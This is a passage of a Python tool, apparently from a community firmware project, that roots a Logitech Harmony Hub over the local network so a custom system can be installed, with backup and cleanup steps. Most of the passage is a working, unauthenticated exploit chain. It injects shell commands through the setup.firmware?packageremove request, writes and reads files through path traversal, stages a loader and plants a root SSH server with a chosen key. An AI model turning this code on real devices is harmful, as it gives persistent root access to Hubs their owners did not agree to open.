    return (f"\n[!] WARNING: the Hub is rooted, but NO stock backup of /cache and /data was made (see the [-] lines "
            f"above). restore_stock.py and a return to stock need it. Fix the cause above, then take it before "
            f"deploying Harmony-NG:\n    python tools/root_hub_lan.py {host} --backup-only{key}\n"
            f"    (tools/backup_hub.py {host} saves only a few configuration paths: a copy in the meantime, not a "
            "stock backup.)")


# --backup-only reaches a Hub rooted earlier: it must still be stock (no Harmony-NG in /data, the
# stock 2.6 kernel). The same rule as tools/root_hub_usb.py.
HUB_STOCK_CHECK = "uname -r; [ -e /data/harmony ] && echo harmony-ng; true"


class HubNotStock(Exception):
    """--backup-only refused: the Hub is no longer stock (said why already); running it again
    cannot help, unlike a failed backup"""


def hub_not_stock_reason(out: str) -> str | None:
    """Why the answer of HUB_STOCK_CHECK is not a stock Hub, or None when it is"""
    lines = out.split()
    if "harmony-ng" in lines:
        return "Harmony-NG is installed (/data/harmony)"
    if lines and not lines[0].startswith("2."):
        return f"it runs Linux {lines[0]}, not the stock 2.6 kernel"
    return None


def backup_stock_partitions(hub_ip: str, priv_key_path: pathlib.Path, backup_only: bool = False) -> pathlib.Path | None:
    """The stock backup of /cache and /data into backups/. backup_only (--backup-only): HubNotStock
    unless the Hub is still stock, and an existing stock_hub_backup_latest.tar is kept
    (restore_stock.py takes that one first)."""
    print("\n[*] Starting automated stock backup of entire /cache and /data partitions...")
    backup_dir = backup_folder()
    backup_location.mkdir(backup_dir)

    timestamp = time.strftime("%Y%m%d_%H%M%S")
    backup_path = backup_dir / f"stock_hub_backup_{timestamp}.tar"
    latest_path = backup_dir / "stock_hub_backup_latest.tar"
    golden_path = backup_dir / "golden_hub_backup.tar"

    if ssh_hostkeys:
        ssh_opts = ["-o", "BatchMode=yes", *ssh_hostkeys.ssh_options(hub_ip), "-o", "LogLevel=ERROR", "-o", "ConnectTimeout=10"]
    else:
        ssh_opts = ["-o", "BatchMode=yes", "-o", "StrictHostKeyChecking=accept-new", "-o", "LogLevel=ERROR", "-o", "ConnectTimeout=10"]

    if priv_key_path.is_file():
        ssh_opts.extend(["-i", str(priv_key_path)])

    target = f"root@{hub_ip}"

    # Check for BusyBox tar capability
    chk_cmd = ["ssh"] + ssh_opts + [
        target,
        "if [ -x /cache/bin/busybox ]; then echo /cache/bin/busybox; elif [ -x /data/harmony/bin/busybox ]; then echo /data/harmony/bin/busybox; elif [ -x /tmp/busybox ]; then echo /tmp/busybox; else echo ''; fi",
    ]
    try:
        res = subprocess.run(chk_cmd, capture_output=True, text=True, timeout=60)
    except (subprocess.TimeoutExpired, OSError) as e:
        print(f"[-] SSH to {hub_ip} did not answer: {ssh_failure_text(e)}")
        print("[-] No stock backup was taken.")
        return None
    if res.returncode != 0:
        print(f"[-] SSH to {hub_ip} failed: {res.stderr.strip() or f'exit status {res.returncode}'}")
        print("[-] No stock backup was taken.")
        return None
    if backup_only:
        try:
            st = subprocess.run(["ssh"] + ssh_opts + [target, HUB_STOCK_CHECK], capture_output=True, text=True,
                                timeout=30)
        except subprocess.TimeoutExpired:
            st = subprocess.CompletedProcess([], 255, "", "timed out after 30 s")
        except OSError as e:
            st = subprocess.CompletedProcess([], 255, "", str(e))
        # an answer without a kernel line (uname missing, a dropped connection) is no answer
        if st.returncode != 0 or not st.stdout.split():
            err = (st.stderr or "").strip() or f"exit status {st.returncode}, no kernel version"
            print(f"[-] The check that the Hub is still stock did not complete ({err}).")
            print("[-] No stock backup was taken.")
            return None
        why = hub_not_stock_reason(st.stdout)
        if why:
            print(f"[-] This Hub is no longer stock: {why}. A backup now would not be a stock backup; nothing "
                  "was saved, and running --backup-only again will not change that. The stock state is only in "
                  f"archives taken before, if any ({backup_dir}: golden_hub_backup.tar, "
                  "stock_hub_backup_<date>.tar; restore_stock.py --backup <file>).")
            raise HubNotStock(why)
    try:
        picked = stage_stock_busybox(target, ssh_opts, res.stdout.strip())
    except (subprocess.TimeoutExpired, OSError) as e:
        print(f"[-] BusyBox for the backup could not be prepared on the Hub: {ssh_failure_text(e)}")
        picked = None
    if picked is None:
        print("[-] No stock backup was made.")
        return None
    bb_bin, uploaded_temp_bb = picked

    print(f"[*] Streaming entire /cache and /data partitions to {backup_path.name}...")
    tar_cmd = f"{bb_bin} tar -cf - /cache /data 2>/dev/null"
    try:
        t0 = time.time()
        with open(backup_path, "wb") as f_out:   # a tar of files: its size is known once it ends
            progress.stream(["ssh"] + ssh_opts + [target, tar_cmd], f_out, progress.Meter(None), timeout=180)

        if not backup_path.is_file() or backup_path.stat().st_size < 1000:
            print("[-] Backup file was not created or is empty.")
            backup_path.unlink(missing_ok=True)
            return None

        with tarfile.open(backup_path, "r:*") as tar:
            members = tar.getnames()
        if not members:
            print("[-] Backup archive has no entries: nothing was read from /cache and /data.")
            backup_path.unlink(missing_ok=True)
            return None

        elapsed = time.time() - t0
        size_mb = backup_path.stat().st_size / (1024 * 1024)
        print(f"[+] Stock backup verified successfully! ({size_mb:.2f} MB, {len(members)} entries in {elapsed:.1f}s)")
        print(f"    Saved to: {backup_path}")

        if backup_only and latest_path.is_file():
            print(f"    Kept: {latest_path.name} (an earlier backup; restore this one with "
                  f"restore_stock.py --backup {backup_path})")
        else:
            shutil.copyfile(backup_path, latest_path)
            print(f"    Updated: {latest_path.name}")
        if not golden_path.is_file():
            shutil.copyfile(backup_path, golden_path)
            print(f"    Created golden baseline: {golden_path.name}")
    except Exception as e:
        print(f"[-] Stock backup failed: {e}")
        backup_path.unlink(missing_ok=True)
        return None
    finally:
        if uploaded_temp_bb:
            cleanup_tmp_busybox(target, ssh_opts)

    return backup_path


def backup_only(host: str, pubkey: str | None) -> int:
    """--backup-only: the stock backup of a Hub rooted earlier; 0 when it was made"""
    try:
        priv_key, _pub_key, _pub_text = resolve_ssh_key(pubkey, generate=False)
    except (OSError, ValueError, subprocess.SubprocessError) as e:
        print(f"[-] SSH key: {e}")
        return 1
    try:
        made = backup_stock_partitions(host, priv_key, backup_only=True)
    except HubNotStock:
        return 1
    if made is None:
        print(no_stock_backup_warning(host, pubkey))
        return 1
    return 0


def stock_backup_step(host: str, priv_key: pathlib.Path, no_backup: bool,
                      pubkey: str | None = None) -> tuple[str, str | None]:
    """The stock backup after the rooting: (the summary's "Stock backup" value, the warning to
    print after the summary or None)"""
    if no_backup:
        return "skipped (--no-backup)", None
    if backup_stock_partitions(host, priv_key) is not None:
        return "saved", None
    return "NOT MADE", no_stock_backup_warning(host, pubkey)


def open_root_shell(host: str, private_key: pathlib.Path) -> int:
    if ssh_hostkeys:
        opts = ssh_hostkeys.ssh_options(host)
    else:
        opts = ["-o", "StrictHostKeyChecking=accept-new"]

    ssh_cmd = [
        "ssh",
        "-i", str(private_key),
        "-o", "IdentitiesOnly=yes",
        *opts,
        f"root@{host}",
    ]
    print(f"\n[*] Opening an interactive root shell on the Hub (root@{host}).")
    print("[*] Type 'exit' to get back to your computer's terminal before you run python tools/...")
    print("[*] (Leaving the shell does not restart the Hub.)")
    return subprocess.call(ssh_cmd)


def inject_shell_cmd(xmpp: XmppTransport, host: str, hbus_port: int, domain: str, cmd: str) -> bool:
    """Execute a shell command on the Hub via setup.firmware?packageremove injection."""
    pkg_cmd = f"__nonexistent__; {cmd}"
    resp = xmpp.call("setup.firmware?packageremove", {"name": pkg_cmd}, 20)
    if resp.code == "200":
        return True
    if check_tcp_port(host, hbus_port, 1.5):
        for hub_id in discover_hub_ids_http(host, hbus_port):
            try:
                ws = WebSocketTransport(host, hub_id, hbus_port, domain)
                ws_resp = ws.call("setup.firmware?packageremove", {"name": pkg_cmd}, 20)
                if response_code(ws_resp) == "200":
                    return True
            except Exception:
                pass
    return False


def inject_write_text(xmpp: XmppTransport, host: str, hbus_port: int, domain: str, remote_path: str, text: str) -> None:
    """Write text to remote_path via setup.firmware?packageremove shell injection."""
    parent = remote_path.rsplit("/", 1)[0]
    if not inject_shell_cmd(xmpp, host, hbus_port, domain, f"/bin/busybox mkdir -p '{parent}'"):
        raise RuntimeError(f"packageremove injection failed creating {parent}")

    # Split into <=900-char pieces to avoid truncation of the 'name' parameter,
    # and use the shell builtin printf (BusyBox on stock Hub lacks printf).
    piece_size = 900
    for i in range(0, max(1, len(text)), piece_size):
        piece = text[i:i + piece_size]
        escaped = piece.replace("'", "'\\''")
        op = ">" if i == 0 else ">>"
        cmd = f"printf '%s' '{escaped}' {op} '{remote_path}'"
        if not inject_shell_cmd(xmpp, host, hbus_port, domain, cmd):
            raise RuntimeError(f"packageremove injection failed writing {remote_path} (piece {i})")


def check_persistence(host: str, ssh_opts: list[str]) -> bool | None:
    """Whether the files that start SSH at boot are on the Hub; None: the check did not run."""
    res = subprocess.run(
        ["ssh"] + ssh_opts + [
            f"root@{host}",
            "for f in /usr/sbin/dropbear /etc/dropbear/authorized_keys /etc/tdeenable; do [ -e \"$f\" ] || echo \"MISSING:$f\"; done; echo CHECKED",
        ],
        capture_output=True,
        text=True,
    )
    if res.returncode != 0 or "CHECKED" not in res.stdout:
        return None
    return "MISSING:" not in res.stdout


def persistence_lines(session_only: bool, ssh_persists: bool | None) -> list[str]:
    """The summary's Persistence lines; none when SSH survives a restart."""
    if session_only or ssh_persists is False:
        return ["  Persistence:  SESSION-ONLY (/ is read-only; SSH will NOT survive reboot",
                "                until you run deploy_hub.py or install_kernel6.py)"]
    if ssh_persists is None:
        return ["  Persistence:  NOT VERIFIED (the check over SSH failed; do not restart the Hub",
                "                before you run deploy_hub.py or install_kernel6.py)"]
    return []


def persistence_summary(host: str, ssh_opts: list[str], session_only: bool) -> list[str]:
    """Run the SSH persistence check and return the summary's Persistence lines."""
    return persistence_lines(session_only, check_persistence(host, ssh_opts))


def main() -> None:
    parser = argparse.ArgumentParser(description="Logitech Harmony Hub LAN Root & Persistence Tool")
    parser.add_argument("host", nargs="?", help="Harmony Hub LAN IP address")
    parser.add_argument("--pubkey", help="Path to SSH public key (default: ~/.ssh/harmony_owner_ed25519.pub)")
    parser.add_argument("--dropbear-binary", help="Path to MIPS Dropbear multi-call binary")
    parser.add_argument("--xmpp-port", type=int, default=DEFAULT_XMPP_PORT, help="XMPP port (default: 5222)")
    parser.add_argument("--hbus-port", type=int, default=DEFAULT_HBUS_PORT, help="HBus HTTP port (default: 8088)")
    parser.add_argument("--domain", default=DEFAULT_DOMAIN, help="Service domain (default: svcs.myharmony.com)")
    parser.add_argument("--chunk-size", type=int, default=DEFAULT_CHUNK_SIZE, help="Upload chunk size (default: 1000)")
    parser.add_argument("--no-backup", action="store_true",
                        help="Skip automated stock partition backup (asked first: it is the only way back to Logitech's "
                             "firmware)")
    backup_skip.add_options(parser, skip_file=False)
    parser.add_argument("--backup-only", action="store_true",
                        help="Only take the stock backup of /cache and /data of a Hub rooted earlier: when the "
                             "automatic one failed")
    parser.add_argument("--no-shell", action="store_true", help="Do not open an interactive SSH shell after rooting")
    parser.add_argument("--dry-run", action="store_true", help="Validate payload and keys locally; do not contact Hub")

    if ssh_hostkeys:
        ssh_hostkeys.add_reset_option(parser, "the Hub")
    backup_location.add_option(parser)

    args = parser.parse_args()
    backup_location.use_option(args.backup_dir)

    print("=" * 70)
    print(" LOGITECH HARMONY HUB LAN ROOT & PERSISTENCE TOOL (XMPP)")
    print("=" * 70)

    host = args.host.strip() if args.host else ""
    if not host and not args.dry_run:
        try:
            host = input("Enter Harmony Hub IP address: ").strip()
        except EOFError:
            sys.exit("[-] Error: Hub IP address is required (no interactive terminal).")
    if not host and not args.dry_run:
        sys.exit("[-] Error: Hub IP address is required.")

    if ssh_hostkeys and getattr(args, "reset_host_key", False) and not args.dry_run:
        ssh_hostkeys.reset_host(host)

    if args.no_backup and not args.dry_run:
        backup_skip.refuse_or_skip(backup_skip.HUB_STOCK_WHY, args.no_backup_without_rollback, args.backup_only)
    if args.backup_only:
        if args.dry_run:
            sys.exit("[-] Error: --backup-only contacts the Hub; it has no dry run.")
        sys.exit(backup_only(host, args.pubkey))

    # 1. Resolve Dropbear Binary & SSH Key
    dropbear_path = find_dropbear_binary(args.dropbear_binary)
    machine = elf_machine(dropbear_path)
    if not machine or machine[0] != 8:
        sys.exit(f"[-] Error: {dropbear_path} is not a MIPS ELF binary ({machine}).")
    print(f"[+] Found MIPS Dropbear binary: {dropbear_path.name} ({dropbear_path.stat().st_size:,} bytes)")

    priv_key, pub_key, pub_text = resolve_ssh_key(args.pubkey)
    print(f"[+] Authorized public key: {pub_text.split()[0]} {pub_text.split()[-1]}")

    package_name = f"hngssh_{int(time.time())}_{os.urandom(2).hex()}"
    stage_path = f"/data/{package_name}_stage"

    manifest, chunks = build_payload(dropbear_path, pub_text, args.chunk_size)
    print(f"[+] Built payload: {len(manifest['files'])} files in {len(chunks)} chunks.")

    if args.dry_run:
        print("[+] Dry-run validation complete. Exiting without making network calls.")
        return

    # 2. Verify Port Reachability & Already-Rooted Guard (L1)
    print(f"\n[*] Probing Hub on {host}...")
    if check_tcp_port(host, DEFAULT_SSH_PORT, 1.5):
        if check_tcp_port(host, 8089, 1.5):
            sys.exit(f"[+] Hub at {host} already has SSH (22) and Harmony-NG WebUI (8089) open; nothing to do.")
        sys.exit(f"[+] SSH (22) is already open on {host}; nothing to do.")
    use_http_post = False
    if not check_tcp_port(host, args.xmpp_port, 2.0):
        print(f"[*] Port {args.xmpp_port} (XMPP) is closed. Checking port {args.hbus_port}...")
        if not check_tcp_port(host, args.hbus_port, 2.0):
            sys.exit(f"[-] Error: Neither port {args.xmpp_port} nor {args.hbus_port} is reachable on {host}.")
        print("[*] Port 8088 reachable. Enabling XMPP via WebSocket preflight...")
        if not enable_xmpp_via_websocket(host, args.hbus_port, args.domain, [], args.xmpp_port):
            print("[!] XMPP 5222 still closed; falling back to HTTP 8088 POST transport.")
            use_http_post = True

    if not use_http_post:
        print(f"[+] XMPP service is active on {host}:{args.xmpp_port}.")

    # 3. Connect to XMPP (or HTTP 8088 POST fallback) & Query Device Info
    transport_cm = HttpPostTransport(host, args.hbus_port) if use_http_post else XmppTransport(host, args.xmpp_port)
    session_only = False
    with transport_cm as xmpp:
        print("[*] Authenticated to XMPP. Querying system info...")
        sysinfo_resp = xmpp.call("connect.sysinfo?get", "", 15)
        sysinfo = parse_sysinfo(sysinfo_resp.payload) if sysinfo_resp.code == "200" else {}
        skin = sysinfo.get("skin") or sysinfo.get("hwSkin") or "?"
        fw_ver = sysinfo.get("fw_ver") or sysinfo.get("version") or sysinfo.get("hubFirmwareVersion") or "?"
        model_name = "Harmony Pro 2400 Hub" if str(skin) in ("115", "0x73") else "Harmony Hub"
        print(f"[+] Connected to {model_name} (Skin: {skin}, Firmware: {fw_ver})")
        if check_tcp_port(host, DEFAULT_SSH_PORT, 1.0):
            sys.exit(f"[+] Dropbear SSH is already listening on {host}:22; nothing to do.")

        # 3b. Diagnostic: provisioning mode. harmony.log?put's direct local-write
        # path (vs. forwarding over hbus to "hot.1", which can return 200 as a
        # no-op) only runs when prefMgr.mode == 3 on the hub. Mode is leaked by
        # setup.account's response ("mode" is absent entirely when unprovisioned).
        acct_resp = xmpp.call("setup.account", "", 15)
        print(f"[*] setup.account -> {fmt_xmpp_resp(acct_resp)}")
        acct_payload = parse_sysinfo(acct_resp.payload) if acct_resp.code == "200" else {}
        raw_mode = acct_payload.get("mode")
        hub_mode = int(raw_mode) if raw_mode is not None and str(raw_mode).lstrip("-").isdigit() else raw_mode
        if hub_mode is None:
            print("    (hub is unprovisioned: 'mode' absent -> the harmony.log?put traversal below")
            print("     will NOT reach its direct local-write branch, which requires mode==3; it will")
            print("     silently forward to hbus node 'hot.1' instead and may report 200 with no effect)")
        elif hub_mode != 3:
            print(f"    (hub provisioned in mode {hub_mode}, not 3: harmony.log?put traversal below")
            print("     will take the hbus-forward branch, not the direct local write; a 200 response")
            print("     from it does NOT prove /etc/tdeenable was created)")

        # 3c. Self-test: confirm the setup.firmware?packageremove shell-injection
        # primitive actually executes and persists, independent of /etc. It
        # always replies 200 regardless of outcome, so prove it via a readback:
        # setup.firmware?packagemanifest returns the parsed contents of
        # <PACKAGE_FOLDER><name>/manifest.json verbatim, which the injected
        # command below writes without touching /etc at all.
        print("\n[*] Self-test: packageremove shell injection -> /pkg/_roottest/manifest.json...")
        probe_cmd = (
            "__nonexistent__; /bin/busybox mkdir -p /pkg/_roottest; "
            "/bin/busybox echo '{\"probe\":true}' > /pkg/_roottest/manifest.json"
        )
        probe_resp = xmpp.call("setup.firmware?packageremove", {"name": probe_cmd}, 20)
        print(f"    setup.firmware?packageremove (probe) -> {fmt_xmpp_resp(probe_resp)}")
        probe_check = xmpp.call("setup.firmware?packagemanifest", {"name": "_roottest"}, 15)
        print(f"    setup.firmware?packagemanifest (readback) -> {fmt_xmpp_resp(probe_check)}")
        probe_data = (parse_sysinfo(probe_check.payload) if probe_check.code == "200" else {}) or {}
        injection_confirmed = bool(probe_data.get("manifest"))
        if injection_confirmed:
            print("[+] Shell injection via packageremove CONFIRMED working (manifest read back).")
        else:
            print("[-] Shell injection via packageremove NOT confirmed: either os.execute() isn't")
            print("    reaching a real shell here, or persistent /pkg writes aren't landing.")
            print("    Treat any 'success' from the /etc/tdeenable attempts below with suspicion.")

        # 4. Open TDE Gate via harmony.log?put Traversal
        print("\n[*] Arming TDE gate (/etc/tdeenable) via harmony.log?put traversal...")
        resp = xmpp.call("harmony.log?put", {"resource": [{"fileName": "../etc/tdeenable", "data": "1\n"}]}, 30)
        print(f"    harmony.log?put -> {fmt_xmpp_resp(resp)}")
        if resp.code != "200":
            print(f"    (harmony.log?put returned {resp.code}; will verify if TDE is already active)")
        print("    (200 here only means the request was accepted; it is NOT proof the write")
        print("     landed on disk -- see connect.jsonfiletransfer?get readback below)")

        # Verify /etc/tdeenable readback
        check_resp = xmpp.call("connect.jsonfiletransfer?get", "path=../../etc&file=tdeenable", 20)
        print(f"    connect.jsonfiletransfer?get -> {fmt_xmpp_resp(check_resp)}")
        if check_resp.code == "594":
            print("[*] TDE gate not active yet; trying setup.firmware?packageremove fallback...")
            if not injection_confirmed:
                print("    (self-test above did not confirm shell injection works at all -- this")
                print("     attempt is unlikely to succeed either, but trying anyway)")
            pkg_cmd = "__nonexistent__; /bin/busybox echo 1 > /etc/tdeenable"
            pkg_resp = xmpp.call("setup.firmware?packageremove", {"name": pkg_cmd}, 20)
            print(f"    setup.firmware?packageremove (XMPP) -> {fmt_xmpp_resp(pkg_resp)}")
            print("    (processCmdPackageRemove always replies 200 regardless of whether the")
            print("     injected shell command actually succeeded -- only the readback below proves it)")
            if pkg_resp.code != "200" and check_tcp_port(host, args.hbus_port, 1.5):
                for hub_id in discover_hub_ids_http(host, args.hbus_port):
                    try:
                        ws = WebSocketTransport(host, hub_id, args.hbus_port, args.domain)
                        ws_resp = ws.call("setup.firmware?packageremove", {"name": pkg_cmd}, 20)
                        print(f"    setup.firmware?packageremove (WS {hub_id}) -> {ws_resp}")
                        if response_code(ws_resp) == "200":
                            break
                    except Exception as exc:
                        print(f"    setup.firmware?packageremove (WS {hub_id}) error: {exc}")
            check_resp = xmpp.call("connect.jsonfiletransfer?get", "path=../../etc&file=tdeenable", 20)
            print(f"    connect.jsonfiletransfer?get -> {fmt_xmpp_resp(check_resp)}")

        if check_resp.code == "594":
            print("[*] Gate still inactive (594); trying a Luaworks app restart in case the")
            print("    write landed but the running process cached a stale tdeEnable() result...")
            try:
                reb_resp = xmpp.call("setup.firmware?reboot", {}, 10)
                print(f"    setup.firmware?reboot -> {fmt_xmpp_resp(reb_resp)}")
            except Exception as exc:
                print(f"    setup.firmware?reboot exception (expected if rebooting): {exc}")
            xmpp.close()
            time.sleep(5)
            if not wait_for_port(host, args.xmpp_port, 120):
                sys.exit("[-] Error: Hub did not return after app restart.")
            xmpp.open()
            check_resp = xmpp.call("connect.jsonfiletransfer?get", "path=../../etc&file=tdeenable", 20)
            print(f"    connect.jsonfiletransfer?get (post-reboot) -> {fmt_xmpp_resp(check_resp)}")

        if injection_confirmed:
            # Sweep any leftover staging/probe files from interrupted runs (L4)
            inject_shell_cmd(xmpp, host, args.hbus_port, args.domain,
                             "/bin/busybox rm -rf /pkg/_roottest /pkg/hngssh_* /data/hngssh_*_stage /cache/hngssh_*_stage")
        tde_active = check_resp.code == "200"
        if tde_active:
            print("[+] SUCCESS: TDE gate confirmed active on persistent overlay!")
        elif injection_confirmed:
            session_only = True
            print("[!] TDE gate inactive (594), but packageremove shell injection is confirmed.")
            print("[*] Staging Dropbear directly to /data without /etc/tdeenable (session-only SSH until deploy/upgrade)...")
        else:
            sys.exit(f"[-] TDE gate verification failed: code={check_resp.code} err={check_resp.error}")

        if injection_confirmed:
            # Check free space on /data before staging (~2 MB needed) (L4)
            inject_shell_cmd(xmpp, host, args.hbus_port, args.domain, "(df -k /data || /bin/busybox df -k /data) > /data/.hngssh_df 2>/dev/null || true")
            df_resp = xmpp.call("connect.jsonfiletransfer?get", "path=../../data&file=.hngssh_df", 10)
            inject_shell_cmd(xmpp, host, args.hbus_port, args.domain, "/bin/busybox rm -f /data/.hngssh_df")
            if df_resp.code == "200" and df_resp.payload:
                lines = str(df_resp.payload).strip().splitlines()
                if len(lines) >= 2:
                    parts = lines[-1].split()
                    if len(parts) >= 4 and parts[3].isdigit():
                        avail_kb = int(parts[3])
                        if avail_kb < 2560:
                            sys.exit(f"[-] Error: Insufficient free space on /data ({avail_kb} KB available, need >= 2560 KB).")

        # 5. Stage Temporary Installer Package (wrapped in try/finally for L4 cleanup)
        completed_ok = False
        try:
            print(f"\n[*] Staging temporary installer package ({package_name})...")
            pkg_abs = f"/pkg/{package_name}"
            stage_chunks_abs = f"{stage_path}/chunks"

            # Write manifest.json for package and create chunks folder
            pkg_manifest = json.dumps({"plugin": package_name})
            if injection_confirmed:
                inject_write_text(xmpp, host, args.hbus_port, args.domain, f"{pkg_abs}/manifest.json", pkg_manifest)
                inject_shell_cmd(xmpp, host, args.hbus_port, args.domain, f"/bin/busybox mkdir -p '{stage_chunks_abs}'")
            else:
                xmpp.call("connect.jsonfiletransfer?put", f"path={data_traversal_path(pkg_abs)}&file=manifest.json&content={pkg_manifest}", 30)
                mkdir_json = json.dumps({"ok": True})
                xmpp.call("connect.jsonfiletransfer?put", f"path={data_traversal_path(stage_chunks_abs)}&file=.mkdir.json&content={mkdir_json}", 30)

            # Write package loader lua and stager parts (harmony.log?put needs mode==3; otherwise use shell injection)
            use_log_put = hub_mode == 3
            loader_lua = build_loader_lua(stage_path)
            stager_parts = split_text(build_stager_lua(stage_path), LUA_CHUNK_SIZE)
            if use_log_put:
                xmpp.call("harmony.log?put", {"resource": [{"fileName": cache_traversal_path(f"{pkg_abs}/{package_name}.lua"), "data": loader_lua}]}, 30)
                xmpp.call("harmony.log?put", {"resource": [{"fileName": cache_traversal_path(f"{stage_path}/loader.count"), "data": f"{len(stager_parts)}\n"}]}, 30)
                for idx, part in enumerate(stager_parts, 1):
                    xmpp.call("harmony.log?put", {"resource": [{"fileName": cache_traversal_path(f"{stage_path}/loader.{idx}"), "data": part}]}, 30)
            else:
                inject_write_text(xmpp, host, args.hbus_port, args.domain, f"{pkg_abs}/{package_name}.lua", loader_lua)
                inject_write_text(xmpp, host, args.hbus_port, args.domain, f"{stage_path}/loader.count", f"{len(stager_parts)}\n")
                for idx, part in enumerate(stager_parts, 1):
                    inject_write_text(xmpp, host, args.hbus_port, args.domain, f"{stage_path}/loader.{idx}", part)

            # Write stage manifest (standalone Lua table so /usr/bin/lua needs no json module)
            stage_manifest_lua = build_manifest_lua(manifest)
            if use_log_put:
                xmpp.call("harmony.log?put", {"resource": [{"fileName": cache_traversal_path(f"{stage_path}/manifest.lua"), "data": stage_manifest_lua}]}, 30)
            else:
                inject_write_text(xmpp, host, args.hbus_port, args.domain, f"{stage_path}/manifest.lua", stage_manifest_lua)

            # 6. Upload Payload Chunks
            print(f"[*] Uploading {len(chunks)} payload chunks...")
            t_upload_start = time.time()
            for idx, chunk_id in enumerate(sorted(chunks), 1):
                if idx == 1 or idx == len(chunks) or idx % 50 == 0:
                    pct = int(idx / len(chunks) * 100)
                    print(f"    Uploaded {idx}/{len(chunks)} chunks ({pct}%)", flush=True)
                if use_log_put:
                    xmpp.call("harmony.log?put", {"resource": [{"fileName": cache_traversal_path(f"{stage_chunks_abs}/{chunk_id}"), "data": chunks[chunk_id]}]}, 30)
                else:
                    inject_write_text(xmpp, host, args.hbus_port, args.domain, f"{stage_chunks_abs}/{chunk_id}", chunks[chunk_id])
            print(f"[+] All chunks uploaded in {time.time() - t_upload_start:.1f}s.")

            # 7. Trigger Installer via harmony.automation?discover (with direct lua fallback)
            print("\n[*] Triggering Hub-side installer via automation discovery...")
            disc_resp = xmpp.call("harmony.automation?discover", f"gatewayType={package_name}", 60)
            if disc_resp.code != "200":
                # Attempt WebSocket fallback if available
                print(f"[-] XMPP automation discovery returned code {disc_resp.code}; trying WebSocket fallback...")
                hub_ids = discover_hub_ids_http(host, args.hbus_port)
                if hub_ids:
                    ws = WebSocketTransport(host, hub_ids[0], args.hbus_port, args.domain)
                    ws.call("harmony.automation?discover", {"gatewayType": package_name}, 60)

            time.sleep(2)
            if injection_confirmed and not check_tcp_port(host, DEFAULT_SSH_PORT, 2.0):
                print("[*] SSH not up yet; triggering stager directly via /usr/bin/lua...")
                lua_cmd = (
                    f"cd /opt/luaworks && /usr/bin/lua -e "
                    f"'local fn=assert(loadfile(\"{pkg_abs}/{package_name}.lua\")); "
                    f"fn(\"{package_name}\"); package.loaded[\"{package_name}\"].discover()'"
                )
                inject_shell_cmd(xmpp, host, args.hbus_port, args.domain, lua_cmd)
                time.sleep(2)

            # Wait for installer result
            if tde_active:
                res_check = xmpp.call("connect.jsonfiletransfer?get", f"path={data_traversal_path(stage_path)}&file=result.json", 20)
                if res_check.code == "200" and res_check.payload:
                    parsed = parse_json_if_string(res_check.payload)
                    if isinstance(parsed, dict) and parsed.get("ok"):
                        print("[+] Hub-side installer executed successfully!")
                    else:
                        err = parsed.get("error") if isinstance(parsed, dict) else "unknown"
                        print(f"[-] Warning: Installer reported: {err}")
            completed_ok = True
        finally:
            if not completed_ok and injection_confirmed:
                try:
                    inject_shell_cmd(
                        xmpp, host, args.hbus_port, args.domain,
                        "/bin/busybox rm -rf /pkg/_roottest /pkg/hngssh_* /data/hngssh_*_stage /cache/hngssh_*_stage /data/.hngssh_df /etc/tdeenable",
                    )
                except Exception:
                    pass

    # 8. Wait for Dropbear SSH on Port 22
    print(f"\n[*] Waiting for Dropbear SSH to answer on {host}:{DEFAULT_SSH_PORT}...")
    if not wait_for_port(host, DEFAULT_SSH_PORT, timeout_s=45):
        sys.exit("[-] Error: Dropbear SSH server did not open port 22 within timeout.")
    print(f"[+] SUCCESS: Root Dropbear SSH is listening on {host}:22!")

    # 9. Clean up staging files over SSH
    if ssh_hostkeys:
        clean_opts = ["-o", "BatchMode=yes", *ssh_hostkeys.ssh_options(host), "-o", "LogLevel=ERROR", "-o", "ConnectTimeout=10"]
    else:
        clean_opts = ["-o", "BatchMode=yes", "-o", "StrictHostKeyChecking=accept-new", "-o", "LogLevel=ERROR", "-o", "ConnectTimeout=10"]
    clean_opts.extend(["-i", str(priv_key)])

    print("[*] Cleaning up temporary installer files on the Hub...")
    clean_cmd = (
        f"rm -rf /data/{package_name}_stage /cache/{package_name}_stage "
        f"/data/hngssh_*_stage /cache/hngssh_*_stage "
        f"/pkg/_roottest /pkg/{package_name} /pkg/hngssh_* "
        f"/data/resources/pkg/{package_name} /cache/resources/pkg/{package_name} 2>/dev/null || true"
    )
    subprocess.run(["ssh"] + clean_opts + [f"root@{host}", clean_cmd], capture_output=True)

    # 10. Stock Partition Backup
    stock_backup, backup_warning = stock_backup_step(host, priv_key, args.no_backup, args.pubkey)

    # 11. Final Summary & Next Steps
    print("\n" + "=" * 70)
    print(" HARMONY HUB LAN ROOTING COMPLETE")
    print("=" * 70)
    print(f"  Host:         {host}")
    print(f"  SSH Port:     22")
    print(f"  SSH Key:      {priv_key}")
    priv_q = ssh_hostkeys.format_ssh_path(priv_key) if ssh_hostkeys else (f'"{priv_key}"' if any(c.isspace() for c in str(priv_key)) else str(priv_key))
    print(f"  Connect:      ssh -i {priv_q} root@{host}")
    print(f"  Stock backup: {stock_backup}")
    for line in persistence_summary(host, clean_opts, session_only):
        print(line)
    print("=" * 70)
    if backup_warning:
        print(backup_warning)
    print("\n[+] NEXT STEP: Upgrade to modern Linux 6.18 Harmony-NG over LAN:")
    print(f"    python tools/install_kernel6.py {host}")
    print("=" * 70 + "\n")

    if not args.no_shell:
        open_root_shell(host, priv_key)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        sys.exit("\n[-] Interrupted by user (if cleanup failed, /data/hngssh_*_stage, /pkg/hngssh_*, or /etc/tdeenable may remain on the Hub).")
